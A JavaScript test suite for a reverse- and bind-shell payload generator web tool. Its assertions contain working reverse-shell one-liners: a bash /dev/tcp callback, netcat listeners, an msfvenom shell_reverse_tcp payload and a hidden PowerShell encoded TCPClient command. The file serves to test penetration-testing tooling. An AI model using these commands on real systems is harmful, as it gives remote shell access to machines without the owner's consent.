import test from 'node:test';
import assert from 'node:assert/strict';

import {
  PAYLOADS,
  LISTENERS,
  FAMILIES,
  LISTENER_BY_ID,
  PAYLOAD_BY_ID,
  OS_OPTIONS,
} from '../public/assets/js/data/payloads.js';
import {
  ENCODINGS,
  base64Utf8,
  buildShareHash,
  checkHost,
  checkPort,
  defaultState,
  encodeTransport,
  familyCounts,
  filterPayloads,
  generate,
  normalizeState,
  rememberPayload,
  selectPayload,
  stateFromQuery,
  toggleFavorite,
  utf16leBase64,
  validateSelection,
  validateTarget,
} from '../public/assets/js/generator.js';

test('catalogue has unique payload and listener ids', () => {
  const ids = PAYLOADS.map((item) => item.id);
  assert.equal(new Set(ids).size, ids.length);
  const listenerIds = LISTENERS.map((item) => item.id);
  assert.equal(new Set(listenerIds).size, listenerIds.length);
  assert.ok(PAYLOADS.length >= 60, 'expected a substantial payload catalogue');
  assert.ok(LISTENERS.length >= 8, 'expected a useful listener catalogue');
  assert.equal(FAMILIES.length, 5);
});

test('every payload has a valid family and every listener reference resolves', () => {
  const familyIds = new Set(FAMILIES.map((family) => family.id));
  for (const item of PAYLOADS) {
    assert.ok(familyIds.has(item.family), `${item.id} has an unknown family`);
    assert.equal(typeof item.name, 'string');
    assert.equal(typeof item.command, 'string');
    assert.ok(item.command.length > 0, `${item.id} is empty`);
    assert.equal(typeof item.summary, 'string');
    assert.ok(item.summary.length > 10, `${item.id} needs a summary`);
    assert.ok(Array.isArray(item.os) && item.os.length > 0, `${item.id} needs target OS metadata`);
    if (item.listener) assert.ok(LISTENER_BY_ID[item.listener], `${item.id} points at a missing listener`);
    if (item.special) assert.ok(['ps-encoded'].includes(item.special), `${item.id} has an unknown transform`);
  }
});

test('templates only contain known placeholders', () => {
  for (const item of PAYLOADS) {
    const leftovers = item.command.replace(/\{(ip|port|shell)\}/g, 'VALUE').match(/\{[A-Za-z_]+\}/g);
    assert.equal(leftovers, null, `${item.id} has unknown placeholders: ${leftovers}`);
  }
  for (const listener of LISTENERS) {
    const leftovers = listener.command.replace(/\{(ip|port|shell|payload)\}/g, 'VALUE').match(/\{[A-Za-z_]+\}/g);
    assert.equal(leftovers, null, `${listener.id} has unknown placeholders: ${leftovers}`);
  }
});

test('default generation produces the bash callback and a netcat listener', () => {
  const state = defaultState();
  const result = generate(state);
  assert.equal(result.entry.id, 'bash-i');
  assert.equal(result.command, 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1');
  assert.equal(result.listener, 'nc -lvnp 4444');
  assert.equal(result.isListener, false);
  assert.equal(result.encoded, false);
  assert.deepEqual(validateTarget(state), { valid: true, errors: [], warnings: [] });
});

test('custom host, port and shell are substituted everywhere in the template', () => {
  const state = normalizeState({ ...defaultState(), host: '192.0.2.55', port: '9001', shell: '/bin/sh' });
  const result = generate(state);
  assert.ok(result.command.includes('192.0.2.55'));
  assert.ok(result.command.includes('9001'));
  assert.ok(result.command.startsWith('/bin/sh -i'));
  assert.ok(!result.command.includes('{ip}'));
  assert.ok(!result.command.includes('{port}'));
  assert.ok(!result.command.includes('{shell}'));
});

test('bracketed IPv6 input is emitted bare for shell consumers', () => {
  const state = normalizeState({ ...defaultState(), host: '[2001:db8::10]' });
  const result = generate(state);
  assert.ok(result.command.includes('/dev/tcp/2001:db8::10/4444'));
  assert.equal(result.command.includes('['), false);
});

test('bind shell generation gives a connect command instead of a listener', () => {
  const state = normalizeState({
    ...defaultState(),
    family: 'bind',
    selected: { ...defaultState().selected, bind: 'bind-nc-e' },
  });
  const result = generate(state);
  assert.equal(result.entry.family, 'bind');
  assert.ok(result.command.includes('nc -lvnp 4444'));
  assert.equal(result.listener, 'nc 10.10.14.5 4444');
});

test('MSFVenom generation produces a matching handler payload', () => {
  const state = normalizeState({
    ...defaultState(),
    family: 'msfvenom',
    selected: { ...defaultState().selected, msfvenom: 'msf-linux-x64' },
  });
  const result = generate(state);
  assert.ok(result.command.startsWith('msfvenom -p linux/x64/shell_reverse_tcp'));
  assert.ok(result.listener.includes('set PAYLOAD linux/x64/shell_reverse_tcp'));
  assert.ok(result.listener.includes('set LHOST 10.10.14.5'));
  assert.ok(result.listener.includes('set LPORT 4444'));
});

test('PowerShell encoded payload is UTF-16LE base64 and decodes back to the source', () => {
  const state = normalizeState({
    ...defaultState(),
    family: 'reverse',
    selected: { ...defaultState().selected, reverse: 'powershell-encoded' },
  });
  const result = generate(state);
  assert.ok(result.command.startsWith('powershell -nop -w hidden -noni -ep bypass -enc '));
  const encoded = result.command.split(' ').at(-1);
  const decoded = Buffer.from(encoded, 'base64').toString('utf16le');
  assert.ok(decoded.includes("New-Object Net.Sockets.TCPClient('10.10.14.5', 4444)"));
  assert.equal(utf16leBase64(decoded), encoded);
});

test('transport encodings are reversible and never pretend to be encryption', () => {
  const sample = 'bash -i';
  assert.equal(encodeTransport(sample, 'none'), sample);
  assert.equal(encodeTransport(sample, 'url'), 'bash%20-i');
  assert.equal(encodeTransport(sample, 'url2'), 'bash%2520-i');
  assert.equal(encodeTransport(sample, 'base64'), 'YmFzaCAtaQ==');
  assert.equal(base64Utf8('✓'), '4pyT');
  assert.equal(encodeTransport(sample, 'base64url'), 'YmFzaCAtaQ');
  assert.deepEqual(ENCODINGS.map((encoding) => encoding.id), ['none', 'url', 'url2', 'base64', 'base64url']);
});

test('target validation rejects empty, malformed and unroutable values but permits hostnames', () => {
  assert.equal(checkHost('').errors.length, 1);
  assert.equal(checkHost('0.0.0.0').errors.length, 1);
  assert.equal(checkHost('999.1.1.1').errors.length, 1);
  assert.equal(checkHost('bad host').errors.length, 1);
  assert.equal(checkHost('relay.example.com').errors.length, 0);
  assert.equal(checkHost('192.0.2.10').errors.length, 0);
  assert.equal(checkHost('2001:db8::1').errors.length, 0);
  assert.equal(checkHost('127.0.0.1').warnings.length, 1);
  assert.equal(checkPort('').errors.length, 1);
  assert.equal(checkPort('0').errors.length, 1);
  assert.equal(checkPort('65536').errors.length, 1);
  assert.equal(checkPort('abc').errors.length, 1);
  assert.equal(checkPort('80').warnings.length, 1);
  assert.equal(checkPort('4444').errors.length, 0);
});

test('shell-token checks warn when the shell kind is obviously wrong', () => {
  const windows = normalizeState({
    ...defaultState(),
    shell: 'bash',
    family: 'reverse',
    selected: { ...defaultState().selected, reverse: 'windows-nc' },
  });
  assert.ok(validateSelection(windows).warnings.some((warning) => warning.includes('Windows')));
  const unix = normalizeState({
    ...defaultState(),
    shell: 'cmd.exe',
    family: 'reverse',
    selected: { ...defaultState().selected, reverse: 'bash-i' },
  });
  assert.ok(validateSelection(unix).warnings.some((warning) => warning.includes('Unix')));
  assert.deepEqual(validateSelection(defaultState()).warnings, []);
  const fixedShell = normalizeState({
    ...defaultState(),
    shell: 'cmd.exe',
    family: 'msfvenom',
    selected: { ...defaultState().selected, msfvenom: 'msf-linux-x64' },
  });
  assert.deepEqual(validateSelection(fixedShell).warnings, []);
});

test('state normalization rejects unknown ids and recovers defaults', () => {
  const state = normalizeState({
    host: 'example.test',
    port: '9001',
    family: 'nope',
    encoding: 'nope',
    shell: 'nope',
    selected: { reverse: 'not-real', bind: 'bind-nc-e' },
    favorites: ['bash-i', 'bash-i', 'not-real'],
    recent: ['bash-i', 'not-real'],
  });
  assert.equal(state.family, 'reverse');
  assert.equal(state.encoding, 'none');
  assert.equal(state.shell, 'bash');
  assert.equal(state.selected.reverse, 'bash-i');
  assert.deepEqual(state.favorites, ['bash-i']);
  assert.deepEqual(state.recent, ['bash-i']);
});

test('share links round-trip the target and selected payload', () => {
  const state = normalizeState({
    ...defaultState(),
    host: '198.51.100.9',
    port: '3333',
    shell: 'sh',
    encoding: 'url',
  });
  const hash = buildShareHash(state);
  const query = new URLSearchParams(hash.split('?')[1]);
  const restored = stateFromQuery(query, defaultState());
  assert.equal(restored.host, '198.51.100.9');
  assert.equal(restored.port, '3333');
  assert.equal(restored.shell, 'sh');
  assert.equal(restored.encoding, 'url');
  assert.equal(restored.family, 'reverse');
  assert.equal(restored.selected.reverse, 'bash-i');
});

test('OS and text filters narrow the list without losing the selected payload', () => {
  const windows = filterPayloads({ family: 'reverse', os: 'windows', query: '' });
  assert.ok(windows.length > 0);
  assert.ok(windows.every((item) => item.os.includes('windows')));
  const powershell = filterPayloads({ family: 'reverse', os: 'all', query: 'powershell' });
  assert.ok(powershell.some((item) => item.id === 'powershell-1'));
  assert.ok(filterPayloads({ family: 'reverse', os: 'all', query: 'zzzz-no-match' }).length === 0);
  const selected = selectPayload(normalizeState({ ...defaultState(), family: 'reverse', os: 'windows' }), 'powershell-2');
  assert.equal(selected.selected.reverse, 'powershell-2');
  assert.equal(generate(selected).entry.id, 'powershell-2');
});

test('favourites and recents are bounded and de-duplicated', () => {
  let state = defaultState();
  state = toggleFavorite(state, 'bash-i');
  state = toggleFavorite(state, 'powershell-1');
  state = toggleFavorite(state, 'bash-i');
  assert.deepEqual(state.favorites, ['powershell-1']);
  state = rememberPayload(state, 'bash-i');
  state = rememberPayload(state, 'powershell-1');
  state = rememberPayload(state, 'bash-i');
  assert.deepEqual(state.recent, ['bash-i', 'powershell-1']);
  for (const id of PAYLOADS.slice(0, 20).map((item) => item.id)) state = rememberPayload(state, id);
  assert.ok(state.recent.length <= 8);
});

test('family counts match the public catalogue', () => {
  const counts = familyCounts();
  assert.equal(counts.reverse, PAYLOADS.filter((item) => item.family === 'reverse').length);
  assert.equal(counts.bind, PAYLOADS.filter((item) => item.family === 'bind').length);
  assert.equal(counts.msfvenom, PAYLOADS.filter((item) => item.family === 'msfvenom').length);
  assert.equal(counts.listeners, LISTENERS.length);
  assert.equal(counts.upgrade, PAYLOADS.filter((item) => item.family === 'upgrade').length);
});

test('every OS filter has at least one payload', () => {
  for (const os of OS_OPTIONS.filter((item) => item.id !== 'all')) {
    const items = PAYLOADS.filter((item) => item.os.includes(os.id));
    assert.ok(items.length > 0, `no payload for ${os.id}`);
  }
});
